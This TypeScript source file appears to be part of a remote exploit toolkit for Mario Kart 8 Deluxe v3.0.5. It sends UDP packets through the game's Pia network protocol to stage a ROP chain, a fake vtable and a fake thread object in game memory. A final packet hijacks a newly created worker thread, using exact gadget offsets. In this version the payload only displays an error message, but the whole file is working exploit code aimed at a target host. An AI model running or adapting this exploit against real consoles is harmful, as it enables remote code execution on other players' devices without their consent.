/**
 * MK8DX v3.0.5 thread/ROP bridge prototype (static C-off derivation).
 *
 * Milestone 1: use the existing clean-return V3-A/V3-B primitives to create
 * and start one game worker thread through the one-argument main wrapper
 * `main+0x573a90` (v3.0.5 `TaskThread::start`-style helper), then hijack the
 * new thread's vtable callback to the SDK context-restore gadget and run a
 * staged ROP chain in writable main scratch.
 *
 * Why this wrapper (main_305_unpacked.nso, C-off):
 *   0x573a90 takes only x0 = object pointer in scratch and internally calls
 *   `nn::os::CreateThread(ThreadType*, entry=main+0x573728, arg=obj,
 *   stack, stack_size, priority)` using fields from the object:
 *     obj+0x20 = NUL-terminated thread-name string pointer
 *     obj+0x30 = pointer to small "stack meta" struct S:
 *                  S+0x00 = ThreadType allocation slot (0 -> allocate)
 *                  S+0x08 = stack pointer (non-zero -> skip stack allocation)
 *                  S+0x10 = byte cleared by the launcher
 *     obj+0x40 = thread priority (w5)
 *     obj+0x48 = stack size
 *     obj+0x54 = w6; 0x80000000 selects the 6-arg CreateThread overload
 *   On success it calls StartThread and the new thread entry (0x573728)
 *   invokes the object virtual method at [vtable+0x10] with x0 = obj.
 *
 * We stage obj+0x00 = fake vtable in scratch with vtable+0x10 =
 * sdk+0x39cc5c (context restore: loads x2..x30/d0..d31/SP/PC from the object
 * and returns to [obj+0x100] with SP=[obj+0xf8]).  That gives us a ROP stack
 * in scratch with no W^X shellcode:
 *   1. storeX20 gadget writes a marker qword on the worker thread.
 *   2. SDK call gadget calls nn::err::ShowApplicationError(APP_ERR) on the
 *      worker thread (visible proof; update thread was already returned
 *      cleanly by the V3-B packet).
 *   3. If the Error applet is dismissed, the worker calls SleepThread(INT64_MAX)
 *      and then parks as a fallback.
 *
 * All offsets are v3.0.5 (main_305_unpacked.nso) / byte-identical SDK.  The
 * v3.0.4 layout differs by +0x18 in this code region, so this prototype fails
 * closed for profiles other than 3.0.5.  Pure packet builders; the sender
 * performs network I/O.
 */

import { MAX_DISPLAY_TEXT_BYTES, SURVIVABLE_PACKET_GAP_MS } from "../../core/constants.ts";
import { checkU64 } from "../../core/check.ts";
import { buildApplicationErrorArg } from "../../core/error_arg.ts";
import { delay, type Logger } from "../../core/logger.ts";
import type { UdpSocket } from "../../core/udp.ts";
import type { ResolvedExploitOptions } from "../../options.ts";
import type { VersionProfile } from "../types.ts";
import { V305_PROFILE } from "../v305/profile.ts";
import {
  buildV304B1Packet,
  buildV304B1SurvivableCallPayload,
  buildV304B1SurvivableWritePayload,
  type V304B1BuildResult
} from "./rop.ts";

/** Main-relative offsets derived from main_305_unpacked.nso (C-off). */
export const V305_BRIDGE_MAIN_OFFSETS = {
  /** Object-only thread launcher wrapper (`TaskThread`-style start). */
  threadLauncher: 0x573a90,
  /** `str x20,[x19]; ldp x29,x30,[sp,#0x10]; ldp x20,x19,[sp],#0x20; ret`. */
  storeX20: 0x73c40,
  /** Scratch base; the bridge uses the verified zero run main+0x129b000..0x129d000. */
  scratch: 0x129b000
} as const;

/** SDK-relative offsets (SDK binary byte-identical on v3/v4; sdk_base is runtime-resolved). */
export const V305_BRIDGE_SDK_OFFSETS = {
  /** Restore context gadget: loads x2..x30, x0/x1, SP, PC from [x0]. */
  restoreContext: 0x39cc5c,
  /** `mov x0,x19; blr x20; mov w0,#1; ldp x29,x30,[sp,#0x10]; ldp x20,x19,[sp],#0x20; ret`. */
  callGadget: 0x39a068,
  /** `b .` fallback park loop. */
  parkLoop: 0x23794,
  /** nn::err::ShowApplicationError(ApplicationErrorArg const&). */
  showApplicationError: 0x11a770,
  /** nn::os::SleepThread(nn::TimeSpan). */
  sleepThread: 0x904f8
} as const;

/**
 * Scratch layout relative to main+0x129b000.  The verified zero run is
 * main+0x129a943..main+0x129d000 (0x26bd bytes); the bridge uses
 * main+0x129b000..main+0x129d000 plus the zero slack below it as the
 * downward-growing worker call stack:
 *   [0x13a0,0x1400) staged worker ROP chain (frames read upward from SP)
 *   [0x1400,0x1c40) ApplicationErrorArg message/code stores (<=36-byte budget)
 *   [0x1c40,0x1e50) fake thread object + context-restore slots (0x210 bytes)
 *   [0x1e60,0x1e78) fake vtable (only +0x10 populated)
 *   [0x1e80,0x1e88) NUL-terminated thread name "mk8dxbr"
 *   [0x1ec0,0x1ed1) stack meta S (S[0]=ThreadType slot, S[8]=stack slot, S[0x10] byte)
 *   [0x1ef8,0x1f00) worker marker qword target
 *
 * Important stack-direction rule: normal callees called from the worker ROP
 * chain (ShowApplicationError) grow SP downward from ROP+0x20, so the staged
 * object/APP_ERR data sits ABOVE the ROP frames and is never overwritten.
 * The worker thread's own CreateThread stack is allocated by the game
 * allocator via main+0x573a90 (S[0]=0, S[8]=0; Pia init clears the
 * 0x13406a8 flag that would skip the stack allocation), leaving the whole
 * zero run available as safe downward stack space (~0x1a7d bytes below the
 * ROP call SP, from main+0x129c3c0 down to the zero-run start main+0x129a943).
 */
export const V305_BRIDGE_LAYOUT = {
  ropStack: 0x13a0,
  appError: 0x1400,
  object: 0x1c40,
  vtable: 0x1e60,
  threadName: 0x1e80,
  stackMeta: 0x1ec0,
  marker: 0x1ef8,
  windowSize: 0x2000
} as const;

/** Byte offsets inside the fake thread object / restore context at layout.object. */
export const V305_BRIDGE_OBJECT_OFFSETS = {
  /** Fake vtable pointer, also new x0 after restore. */
  vtable: 0x00,
  /** Thread name pointer (also new x4 after restore). */
  threadName: 0x20,
  /** Stack meta S pointer (also new x6 after restore). */
  stackMeta: 0x30,
  /** Priority passed to CreateThread/SetThreadPriority (also new x8). */
  priority: 0x40,
  /** Stack size passed to CreateThread (also new x9). */
  stackSize: 0x48,
  /** Qword whose high 32 bits (+0x54) select the 6-arg CreateThread overload. */
  coreArg: 0x50,
  /** Context-restore x19 = marker destination address. */
  x19: 0x98,
  /** Context-restore x20 = marker value. */
  x20: 0xa0,
  /** Context-restore SP = staged worker ROP stack address. */
  sp: 0xf8,
  /** Context-restore PC = first worker gadget (storeX20). */
  pc: 0x100,
  /** Size of the context image read by the SDK restore gadget (through d31). */
  contextBytes: 0x210
} as const;

/** Qword offsets inside the staged worker ROP stack at layout.ropStack. */
export const V305_BRIDGE_ROP_OFFSETS = {
  /** Frame consumed by storeX20 getting x20=ShowApplicationError, x19=APP_ERR, x30=callGadget. */
  storeFrameX20: 0x00,
  storeFrameX19: 0x08,
  storeFrameX30: 0x18,
  /** Frame consumed by the first call gadget if ShowApplicationError returns. */
  callFrameX20: 0x20,
  callFrameX19: 0x28,
  callFrameX30: 0x38,
  /** Fallback return after SleepThread if it ever returns. */
  fallbackX30: 0x58
} as const;

export const V305_BRIDGE_THREAD_NAME = "mk8dxbr";
export const V305_BRIDGE_THREAD_NAME_QWORD = Buffer.from(`${V305_BRIDGE_THREAD_NAME}\0`, "ascii").readBigUInt64LE(0);
export const V305_BRIDGE_MARKER_VALUE = Buffer.from("MK8DXBRG", "ascii").readBigUInt64LE(0);
export const V305_BRIDGE_PRIORITY = 0x10;
export const V305_BRIDGE_THREAD_STACK_SIZE = 0x4000;
export const V305_BRIDGE_SLEEP_NS = 0x7fffffffffffffffn;
/** High 32 bits of the qword at obj+0x50 are w6 at obj+0x54 = 0x80000000. */
export const V305_BRIDGE_CORE_QWORD = 0x8000000000000000n;

export interface V305BridgeWrite {
  label: string;
  /** Offset relative to main scratch base main+0x129b000 (layout offset). */
  layoutOffset: number;
  /** Main-relative address written by the V3-A clean-write packet. */
  mainRelativeOffset: bigint;
  /** Absolute address targeted by the V3-A clean-write packet. */
  address: bigint;
  value: bigint;
  buildResult: V304B1BuildResult;
  packet: Buffer;
}

export interface V305BridgePlan {
  profile: VersionProfile;
  mainBase: bigint;
  sdkBase: bigint;
  scratchRelative: bigint;
  scratchAbs: bigint;
  appErrorAbs: bigint;
  objectAbs: bigint;
  vtableAbs: bigint;
  threadNameAbs: bigint;
  stackMetaAbs: bigint;
  markerAbs: bigint;
  ropStackAbs: bigint;
  threadStackSize: number;
  threadLauncherAbs: bigint;
  storeGadgetAbs: bigint;
  restoreContextAbs: bigint;
  callGadgetAbs: bigint;
  parkLoopAbs: bigint;
  showApplicationErrorAbs: bigint;
  sleepThreadAbs: bigint;
  appErrorStores: Array<{ offset: number; value: bigint }>;
  writes: V305BridgeWrite[];
  stagingPackets: Buffer[];
  threadLaunchResult: V304B1BuildResult;
  threadLaunchPacket: Buffer;
  totalPackets: number;
}

/**
 * Build the complete pure v3.0.5 thread-bridge plan: V3-A qword staging
 * packets for ApplicationErrorArg + fake object/context + fake vtable +
 * thread name + stack meta + worker ROP chain, followed by the V3-B packet
 * that calls main+0x573a90(objectAbs).
 */
export function buildV305BridgePlan(
  text: string,
  mainBase: bigint,
  profile: VersionProfile = V305_PROFILE
): V305BridgePlan {
  if (profile.chain !== "v304-b1-rop") {
    throw new Error(`v3.0.5 thread bridge requires a v3 B-1 profile, got ${profile.id} (${profile.chain})`);
  }
  if (profile.id !== "3.0.5") {
    throw new Error(
      `v3.0.5 thread bridge prototype only supports profile 3.0.5; profile ${profile.id} has unverified ` +
        "main+0x573a90/main+0x573728 thread-wrapper offsets"
    );
  }
  if (profile.offsets.scratch !== V305_BRIDGE_MAIN_OFFSETS.scratch) {
    throw new Error(
      `v3.0.5 thread bridge expects scratch main+0x${V305_BRIDGE_MAIN_OFFSETS.scratch.toString(16)}, ` +
        `got main+0x${profile.offsets.scratch.toString(16)}`
    );
  }
  checkU64(mainBase, "mainBase");
  if ((mainBase & 0xfffn) !== 0n) {
    throw new RangeError(
      `v3.0.5 thread bridge requires a page-aligned mainBase (worker stack derivation), got 0x${mainBase.toString(16)}`
    );
  }
  const appErrorBuild = buildApplicationErrorArg(text);
  if (appErrorBuild.textBytes.length > MAX_DISPLAY_TEXT_BYTES) {
    throw new RangeError(
      `v3.0.5 thread bridge supports at most ${MAX_DISPLAY_TEXT_BYTES} ASCII bytes, got ${appErrorBuild.textBytes.length}`
    );
  }
  for (const store of appErrorBuild.stores) {
    if (store.offset < 0 || V305_BRIDGE_LAYOUT.appError + store.offset + 8 > V305_BRIDGE_LAYOUT.object) {
      throw new RangeError(
        `ApplicationErrorArg store offset 0x${store.offset.toString(16)} would overlap the bridge object ` +
          `at layout+0x${V305_BRIDGE_LAYOUT.object.toString(16)}`
      );
    }
  }

  const scratchRelative = BigInt(V305_BRIDGE_MAIN_OFFSETS.scratch);
  const scratchAbs = checkU64(mainBase + scratchRelative, "v3.0.5 bridge scratch");
  const sdkBase = checkU64(mainBase + BigInt(profile.sdkBaseFromMain), "v3.0.5 bridge sdk base");
  const atLayout = (layoutOffset: number): bigint => {
    if (
      !Number.isInteger(layoutOffset) ||
      layoutOffset < 0 ||
      layoutOffset + 8 > V305_BRIDGE_LAYOUT.windowSize
    ) {
      throw new RangeError(`v3.0.5 thread bridge layout offset 0x${layoutOffset.toString(16)} out of scratch window`);
    }
    return scratchAbs + BigInt(layoutOffset);
  };

  const appErrorAbs = atLayout(V305_BRIDGE_LAYOUT.appError);
  const objectAbs = atLayout(V305_BRIDGE_LAYOUT.object);
  const vtableAbs = atLayout(V305_BRIDGE_LAYOUT.vtable);
  const threadNameAbs = atLayout(V305_BRIDGE_LAYOUT.threadName);
  const stackMetaAbs = atLayout(V305_BRIDGE_LAYOUT.stackMeta);
  const markerAbs = atLayout(V305_BRIDGE_LAYOUT.marker);
  const ropStackAbs = atLayout(V305_BRIDGE_LAYOUT.ropStack);

  const threadLauncherAbs = checkU64(
    mainBase + BigInt(V305_BRIDGE_MAIN_OFFSETS.threadLauncher),
    "v3.0.5 thread launcher"
  );
  const storeGadgetAbs = checkU64(mainBase + BigInt(V305_BRIDGE_MAIN_OFFSETS.storeX20), "v3.0.5 storeX20 gadget");
  const restoreContextAbs = checkU64(
    sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.restoreContext),
    "v3.0.5 restore-context gadget"
  );
  const callGadgetAbs = checkU64(sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.callGadget), "v3.0.5 call gadget");
  const parkLoopAbs = checkU64(sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.parkLoop), "v3.0.5 park loop");
  const showApplicationErrorAbs = checkU64(
    sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.showApplicationError),
    "v3.0.5 ShowApplicationError"
  );
  const sleepThreadAbs = checkU64(
    sdkBase + BigInt(V305_BRIDGE_SDK_OFFSETS.sleepThread),
    "v3.0.5 SleepThread"
  );

  const writes: V305BridgeWrite[] = [];
  const pushWrite = (layoutOffset: number, value: bigint, label: string): void => {
    if ((layoutOffset & 7) !== 0) {
      throw new RangeError(`v3.0.5 thread bridge write offset 0x${layoutOffset.toString(16)} is not 8-byte aligned`);
    }
    const mainRelativeOffset = BigInt(V305_BRIDGE_MAIN_OFFSETS.scratch) + BigInt(layoutOffset);
    const address = atLayout(layoutOffset);
    const checkedValue = checkU64(value, `v3.0.5 bridge write ${label}`);
    const buildResult = buildV304B1SurvivableWritePayload(mainBase, checkedValue, mainRelativeOffset, { profile });
    writes.push({
      label,
      layoutOffset,
      mainRelativeOffset,
      address,
      value: checkedValue,
      buildResult,
      packet: buildV304B1Packet(buildResult.payload)
    });
  };

  // 1) ApplicationErrorArg words for the worker-thread ShowApplicationError.
  for (const store of appErrorBuild.stores) {
    pushWrite(
      V305_BRIDGE_LAYOUT.appError + store.offset,
      store.value,
      `ApplicationErrorArg+0x${store.offset.toString(16)}`
    );
  }

  // 2) Fake vtable: [vtable+0x10] = SDK restore-context gadget.
  pushWrite(
    V305_BRIDGE_LAYOUT.vtable + 0x10,
    restoreContextAbs,
    "fake vtable[+0x10]=restore-context"
  );

  // 3) NUL-terminated thread name (8 bytes including NUL).
  pushWrite(V305_BRIDGE_LAYOUT.threadName, V305_BRIDGE_THREAD_NAME_QWORD, "thread name");

  // 4) Stack meta S: zero ThreadType and stack slots so main+0x573a90
  // allocates a fresh ThreadType and stack block from the game allocator.
  pushWrite(V305_BRIDGE_LAYOUT.stackMeta + 0x00, 0n, "stackMeta[0]=ThreadType slot reset");
  pushWrite(V305_BRIDGE_LAYOUT.stackMeta + 0x08, 0n, "stackMeta[8]=stack slot reset (allocator path)");

  // 5) Staged worker ROP chain.
  const ropAt = (offset: number): number => V305_BRIDGE_LAYOUT.ropStack + offset;
  pushWrite(ropAt(V305_BRIDGE_ROP_OFFSETS.storeFrameX20), showApplicationErrorAbs, "ROP frame0 x20=ShowApplicationError");
  pushWrite(ropAt(V305_BRIDGE_ROP_OFFSETS.storeFrameX19), appErrorAbs, "ROP frame0 x19=ApplicationErrorArg");
  pushWrite(ropAt(V305_BRIDGE_ROP_OFFSETS.storeFrameX30), callGadgetAbs, "ROP frame0 x30=call gadget");
  pushWrite(ropAt(V305_BRIDGE_ROP_OFFSETS.callFrameX20), sleepThreadAbs, "ROP frame1 x20=SleepThread");
  pushWrite(ropAt(V305_BRIDGE_ROP_OFFSETS.callFrameX19), V305_BRIDGE_SLEEP_NS, "ROP frame1 x19=INT64_MAX ns");
  pushWrite(ropAt(V305_BRIDGE_ROP_OFFSETS.callFrameX30), callGadgetAbs, "ROP frame1 x30=call gadget");
  pushWrite(ropAt(V305_BRIDGE_ROP_OFFSETS.fallbackX30), parkLoopAbs, "ROP fallback x30=park loop");

  // 6) Fake thread object + context-restore state.
  const obj = V305_BRIDGE_OBJECT_OFFSETS;
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.vtable, vtableAbs, "object+0x00 vtable");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.threadName, threadNameAbs, "object+0x20 thread name ptr");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.stackMeta, stackMetaAbs, "object+0x30 stack meta ptr");
  pushWrite(
    V305_BRIDGE_LAYOUT.object + obj.priority,
    BigInt(V305_BRIDGE_PRIORITY),
    "object+0x40 priority"
  );
  pushWrite(
    V305_BRIDGE_LAYOUT.object + obj.stackSize,
    BigInt(V305_BRIDGE_THREAD_STACK_SIZE),
    "object+0x48 stack size"
  );
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.coreArg, V305_BRIDGE_CORE_QWORD, "object+0x54 w6=0x80000000");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.x19, markerAbs, "object+0x98 restore x19=marker addr");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.x20, V305_BRIDGE_MARKER_VALUE, "object+0xa0 restore x20=marker value");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.sp, ropStackAbs, "object+0xf8 restore SP=ROP stack");
  pushWrite(V305_BRIDGE_LAYOUT.object + obj.pc, storeGadgetAbs, "object+0x100 restore PC=storeX20");

  const threadLaunchResult = buildV304B1SurvivableCallPayload(
    mainBase,
    V305_BRIDGE_MAIN_OFFSETS.threadLauncher,
    objectAbs,
    { profile }
  );
  const threadLaunchPacket = buildV304B1Packet(threadLaunchResult.payload);

  return {
    profile,
    mainBase,
    sdkBase,
    scratchRelative,
    scratchAbs,
    appErrorAbs,
    objectAbs,
    vtableAbs,
    threadNameAbs,
    stackMetaAbs,
    markerAbs,
    ropStackAbs,
    threadStackSize: V305_BRIDGE_THREAD_STACK_SIZE,
    threadLauncherAbs,
    storeGadgetAbs,
    restoreContextAbs,
    callGadgetAbs,
    parkLoopAbs,
    showApplicationErrorAbs,
    sleepThreadAbs,
    appErrorStores: appErrorBuild.stores.map((store) => ({ offset: store.offset, value: store.value })),
    writes,
    stagingPackets: writes.map((write) => write.packet),
    threadLaunchResult,
    threadLaunchPacket,
    totalPackets: writes.length + 1
  };
}

export interface V305BridgeSummary {
  packetsSent: number;
  stagingPackets: number;
  callPacketLength: number;
  lastPacketLength: number;
  innerLen: number;
  bodyLen: number;
  rawLen: number;
  scratch: bigint;
  scratchRelative: bigint;
  callTarget: bigint;
  callArg: bigint;
  stores: Array<{ offset: number; value: bigint }>;
  callResult: V304B1BuildResult;
  objectAbs?: bigint;
  markerAbs?: bigint;
  markerValue?: bigint;
  ropStackAbs?: bigint;
}

/**
 * Send the bridge staging V3-A packets (one qword per packet with the
 * clean-return 100 ms gap) and finally the V3-B thread-launch packet.
 */
export async function sendV305ThreadBridgePackets(
  options: ResolvedExploitOptions,
  profile: VersionProfile,
  socketB: UdpSocket,
  mainBase: bigint,
  logger: Logger,
  stageLabel = "[5/6]",
  delayFn: (ms: number) => Promise<void> = delay
): Promise<V305BridgeSummary> {
  const plan = buildV305BridgePlan(options.text, mainBase, profile);
  logger.info(
    `${stageLabel} v3.0.5 thread bridge: staging ${plan.writes.length} V3-A clean-write qwords at scratch ` +
      `main+0x${plan.scratchRelative.toString(16)} (fits zero run main+0x129b000..+0x2000), then one V3-B call to ` +
      `thread launcher main+0x${V305_BRIDGE_MAIN_OFFSETS.threadLauncher.toString(16)} with x0=` +
      `0x${plan.objectAbs.toString(16)}...`
  );
  logger.debug(
    `${stageLabel} bridge addresses: rop=0x${plan.ropStackAbs.toString(16)} appErr=0x${plan.appErrorAbs.toString(16)} ` +
      `obj=0x${plan.objectAbs.toString(16)} vtable=0x${plan.vtableAbs.toString(16)} ` +
      `name=0x${plan.threadNameAbs.toString(16)} stackMeta=0x${plan.stackMetaAbs.toString(16)} ` +
      `marker=0x${plan.markerAbs.toString(16)} workerStackSize=0x${plan.threadStackSize.toString(16)} ` +
      `sdkBase=0x${plan.sdkBase.toString(16)}`
  );
  logger.debug(
    `${stageLabel} bridge worker chain: marker=0x${V305_BRIDGE_MARKER_VALUE.toString(16)} at ` +
      `0x${plan.markerAbs.toString(16)}; restoreContext=0x${plan.restoreContextAbs.toString(16)}; ` +
      `storeX20=0x${plan.storeGadgetAbs.toString(16)}; ShowApplicationError=0x${plan.showApplicationErrorAbs.toString(16)}; ` +
      `callGadget=0x${plan.callGadgetAbs.toString(16)}; SleepThread=0x${plan.sleepThreadAbs.toString(16)}`
  );

  for (let i = 0; i < plan.writes.length; i += 1) {
    const write = plan.writes[i];
    await socketB.send(write.packet, options.piaPort, options.targetHost);
    logger.debug(
      `${stageLabel} bridge V3-A ${i + 1}/${plan.writes.length}: ${write.label} = ` +
        `0x${write.value.toString(16)} -> 0x${write.address.toString(16)} ` +
        `(layout+0x${write.layoutOffset.toString(16)}, main+0x${write.mainRelativeOffset.toString(16)}), ` +
        `raw=0x${write.packet.length.toString(16)}`
    );
    await delayFn(SURVIVABLE_PACKET_GAP_MS);
  }

  await socketB.send(plan.threadLaunchPacket, options.piaPort, options.targetHost);
  logger.info(
    `${stageLabel} Sent V3-B thread-launch B-1 packet from ${socketB.boundAddress()} to ` +
      `${options.targetHost}:${options.piaPort} (raw=0x${plan.threadLaunchPacket.length.toString(16)}): ` +
      `main+0x${V305_BRIDGE_MAIN_OFFSETS.threadLauncher.toString(16)}(obj=0x${plan.objectAbs.toString(16)}). ` +
      `Success criterion: a new worker thread restores context from scratch and displays the Error applet with ` +
      `${JSON.stringify(options.text)}; the Pia update thread returns cleanly, and after applet dismissal the worker ` +
      "sleeps (game UI remains alive)."
  );
  await delayFn(options.waitMs);

  return {
    packetsSent: plan.totalPackets,
    stagingPackets: plan.writes.length,
    callPacketLength: plan.threadLaunchPacket.length,
    lastPacketLength: plan.threadLaunchPacket.length,
    innerLen: plan.threadLaunchResult.innerLen,
    bodyLen: plan.threadLaunchResult.bodyLen,
    rawLen: plan.threadLaunchResult.rawLen,
    scratch: plan.scratchAbs,
    scratchRelative: plan.scratchRelative,
    callTarget: plan.threadLauncherAbs,
    callArg: plan.objectAbs,
    stores: plan.writes.map((write) => ({ offset: write.layoutOffset, value: write.value })),
    callResult: plan.threadLaunchResult,
    objectAbs: plan.objectAbs,
    markerAbs: plan.markerAbs,
    markerValue: V305_BRIDGE_MARKER_VALUE,
    ropStackAbs: plan.ropStackAbs
  };
}
